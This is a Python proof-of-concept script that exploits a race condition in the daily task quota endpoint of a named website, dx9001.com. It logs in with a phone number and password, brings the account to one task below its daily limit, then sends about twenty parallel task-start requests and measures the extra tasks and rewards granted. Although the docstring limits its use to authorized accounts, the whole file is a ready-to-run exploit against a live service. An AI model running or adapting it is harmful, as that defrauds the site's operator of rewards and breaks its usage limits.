#!/usr/bin/env python3
"""
Bounded PoC for the /currency/task/start daily quota race condition.

Default mode is read-only status. Modes that send task-start POSTs should only
be run against authorized accounts.

Example full reproduction on an authorized account:
  DX_PASSWORD='(the user password)' python3 dx.py \
    --base-url https://dx9001.com \
    --area-code (the area code) \
    --phone (the user phone number) \
    --password-env DX_PASSWORD \
    --mode full \
    --concurrency 20
"""

from __future__ import annotations

import argparse
import collections
import concurrent.futures
import getpass
import json
import os
import random
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from typing import Any


@dataclass
class ApiResult:
    http: int | None
    ms: float | None
    data: dict[str, Any]

    @property
    def app_code(self) -> Any:
        return self.data.get("code")

    @property
    def msg(self) -> Any:
        return self.data.get("msg")

    @property
    def payload(self) -> Any:
        return self.data.get("data")


class DxQuotaClient:
    def __init__(self, base_url: str, area_code: str, phone: str, password: str):
        self.base_url = base_url.rstrip("/")
        self.api_base = f"{self.base_url}/ssz/api/currency2"
        self.area_code = area_code.lstrip("+")
        self.phone = phone
        self.password = password
        self.token: str | None = None

    def _headers(self) -> dict[str, str]:
        headers = {
            "User-Agent": "Mozilla/5.0 quota-race-poc/1.0",
            "Accept": "application/json, text/plain, */*",
            "Origin": self.base_url,
            "Referer": f"{self.base_url}/#/currency",
        }
        if self.token:
            headers["X-API-TOKEN"] = f"Bearer {self.token}"
        return headers

    def request(self, path: str, method: str = "GET", timeout: int = 25) -> ApiResult:
        req = urllib.request.Request(
            self.api_base + path,
            headers=self._headers(),
            method=method,
        )
        started = time.perf_counter()
        try:
            with urllib.request.urlopen(req, timeout=timeout) as response:
                raw = response.read().decode("utf-8", "replace")
                elapsed_ms = round((time.perf_counter() - started) * 1000, 1)
                return ApiResult(response.status, elapsed_ms, parse_json(raw))
        except urllib.error.HTTPError as exc:
            raw = exc.read().decode("utf-8", "replace")
            elapsed_ms = round((time.perf_counter() - started) * 1000, 1)
            return ApiResult(exc.code, elapsed_ms, parse_json(raw))
        except Exception as exc:  # Network failure, timeout, DNS, etc.
            return ApiResult(None, None, {"error": f"{type(exc).__name__}: {exc}"})

    def login(self) -> ApiResult:
        query = urllib.parse.urlencode(
            {
                "areaCode": self.area_code,
                "phone": self.phone,
                "password": self.password,
            }
        )
        result = self.request(f"/common/login?{query}", method="POST")
        if result.app_code == 200 and isinstance(result.payload, str):
            self.token = result.payload
        return result

    def currency(self, page_size: int = 50) -> tuple[ApiResult, dict[str, Any], list[tuple[int, str]]]:
        result = self.request(
            f"/currency/data?type=all&pageNum=1&pageSize={page_size}",
            method="GET",
        )
        payload = result.payload if isinstance(result.payload, dict) else {}
        stats = payload.get("userTaskStats") or {}
        candidates = []
        for item in payload.get("currencyList") or []:
            task_id = item.get("id")
            if task_id:
                candidates.append((int(task_id), str(item.get("name") or "")))
        return result, stats, candidates

    def start_task(self, task_id: int, timeout: int = 35) -> dict[str, Any]:
        result = self.request(f"/currency/task/start/{task_id}", method="POST", timeout=timeout)
        return {
            "id": task_id,
            "http": result.http,
            "ms": result.ms,
            "code": result.app_code,
            "msg": result.msg,
        }


def parse_json(raw: str) -> dict[str, Any]:
    try:
        parsed = json.loads(raw)
    except Exception:
        return {"raw": raw[:300]}
    return parsed if isinstance(parsed, dict) else {"data": parsed}


def resolve_password(args: argparse.Namespace) -> str:
    if args.password:
        return args.password
    if args.password_env:
        value = os.environ.get(args.password_env)
        if value:
            return value
        raise SystemExit(f"Password env var {args.password_env!r} is not set")
    return getpass.getpass("Password: ")


def print_json(label: str, value: Any) -> None:
    print(f"{label} {json.dumps(value, sort_keys=True)}")


def prepare_to_limit_minus_one(
    client: DxQuotaClient,
    limit: int,
    today: int,
    page_size: int,
    pause: float,
) -> tuple[dict[str, Any], list[dict[str, Any]]]:
    prep_results: list[dict[str, Any]] = []
    used_ids: set[int] = set()

    while today < limit - 1:
        _, stats, candidates = client.currency(page_size=page_size)
        today = int(stats.get("todayRatedTasks", today) or today)
        if today >= limit - 1:
            return stats, prep_results
        if not candidates:
            raise SystemExit("No candidate tasks available during prep")

        task_id, name = next(
            ((tid, label) for tid, label in candidates if tid not in used_ids),
            candidates[0],
        )
        used_ids.add(task_id)
        result = client.start_task(task_id)
        result["name"] = name
        prep_results.append(result)
        print_json("prep_start", result)

        time.sleep(pause)
        _, stats, _ = client.currency(page_size=page_size)
        print_json("prep_stats", stats)
        today = int(stats.get("todayRatedTasks", today) or today)

        if len(prep_results) > limit + 5:
            raise SystemExit("Prep loop exceeded expected attempts; aborting")

    return stats, prep_results


def run_race(
    client: DxQuotaClient,
    concurrency: int,
    page_size: int,
) -> tuple[list[dict[str, Any]], dict[tuple[Any, Any, Any], int], float]:
    _, _, candidates = client.currency(page_size=page_size)
    if not candidates:
        raise SystemExit("No candidate tasks available for race")

    race_ids = [task_id for task_id, _ in candidates[:concurrency]]
    if len(race_ids) < concurrency:
        repeats = (concurrency // max(1, len(race_ids))) + 1
        race_ids = (race_ids * repeats)[:concurrency]
    random.shuffle(race_ids)

    started = time.perf_counter()
    with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as executor:
        results = list(executor.map(client.start_task, race_ids))
    elapsed_ms = round((time.perf_counter() - started) * 1000, 1)

    summary = collections.Counter((r["http"], r["code"], r["msg"]) for r in results)
    return results, dict(summary), elapsed_ms


def main() -> int:
    parser = argparse.ArgumentParser(description="Daily quota race-condition PoC.")
    parser.add_argument("--base-url", default="https://dx9001.com")
    parser.add_argument("--area-code", required=True, help="Phone country/area code, e.g. 33")
    parser.add_argument("--phone", required=True)
    parser.add_argument("--password", help="Password. Prefer --password-env for shell history safety.")
    parser.add_argument("--password-env", help="Environment variable containing the password.")
    parser.add_argument(
        "--mode",
        choices=["status", "prep", "race", "full"],
        default="status",
        help="status=read-only, prep=sequential starts to limit-1, race=parallel starts, full=prep then race",
    )
    parser.add_argument("--concurrency", type=int, default=20)
    parser.add_argument("--page-size", type=int, default=50)
    parser.add_argument("--prep-pause", type=float, default=0.35)
    parser.add_argument("--json-out", help="Optional path to write structured results.")
    args = parser.parse_args()

    password = resolve_password(args)
    client = DxQuotaClient(args.base_url, args.area_code, args.phone, password)

    output: dict[str, Any] = {
        "base_url": args.base_url,
        "area_code": args.area_code,
        "phone": args.phone,
        "mode": args.mode,
        "concurrency": args.concurrency,
    }

    login = client.login()
    print_json(
        "login",
        {
            "http": login.http,
            "ms": login.ms,
            "code": login.app_code,
            "msg": login.msg,
            "token": bool(client.token),
        },
    )
    if not client.token:
        return 2

    _, stats, candidates = client.currency(page_size=args.page_size)
    print_json("initial_stats", stats)
    print_json("candidate_sample", candidates[:12])
    output["initial_stats"] = stats

    limit = int(stats.get("dailyTaskLimit", 0) or 0)
    today = int(stats.get("todayRatedTasks", 0) or 0)
    if not limit:
        raise SystemExit("No dailyTaskLimit in response")

    race_start_stats = stats
    if args.mode in ("prep", "full"):
        if today >= limit:
            raise SystemExit("Account is already at or above limit; cannot prep to limit-1")
        race_start_stats, prep_results = prepare_to_limit_minus_one(
            client,
            limit=limit,
            today=today,
            page_size=args.page_size,
            pause=args.prep_pause,
        )
        output["prep_results"] = prep_results
        print_json("race_start_state", race_start_stats)

    if args.mode in ("race", "full"):
        race_today = int(race_start_stats.get("todayRatedTasks", 0) or 0)
        if race_today != limit - 1:
            raise SystemExit(
                f"Race requires just-below-limit state; got todayRatedTasks={race_today}, "
                f"dailyTaskLimit={limit}"
            )

        race_results, race_summary, elapsed_ms = run_race(
            client,
            concurrency=args.concurrency,
            page_size=args.page_size,
        )
        print(f"parallel_elapsed_ms {elapsed_ms}")
        print_json("race_summary", {str(k): v for k, v in race_summary.items()})
        for result in race_results:
            print_json("race_result", result)

        _, after_stats, _ = client.currency(page_size=args.page_size)
        print_json("after_stats", after_stats)

        before_today = int(race_start_stats.get("todayRatedTasks", 0) or 0)
        after_today = int(after_stats.get("todayRatedTasks", before_today) or before_today)
        before_rewards = float(race_start_stats.get("todayRewards", 0) or 0)
        after_rewards = float(after_stats.get("todayRewards", before_rewards) or before_rewards)
        deltas = {
            "accepted_delta_by_counter": after_today - before_today,
            "reward_delta_by_counter": round(after_rewards - before_rewards, 4),
        }
        print_json("deltas", deltas)
        output.update(
            {
                "race_start_stats": race_start_stats,
                "race_results": race_results,
                "race_summary": {str(k): v for k, v in race_summary.items()},
                "parallel_elapsed_ms": elapsed_ms,
                "after_stats": after_stats,
                "deltas": deltas,
            }
        )

    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump(output, handle, indent=2, sort_keys=True)
            handle.write("\n")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
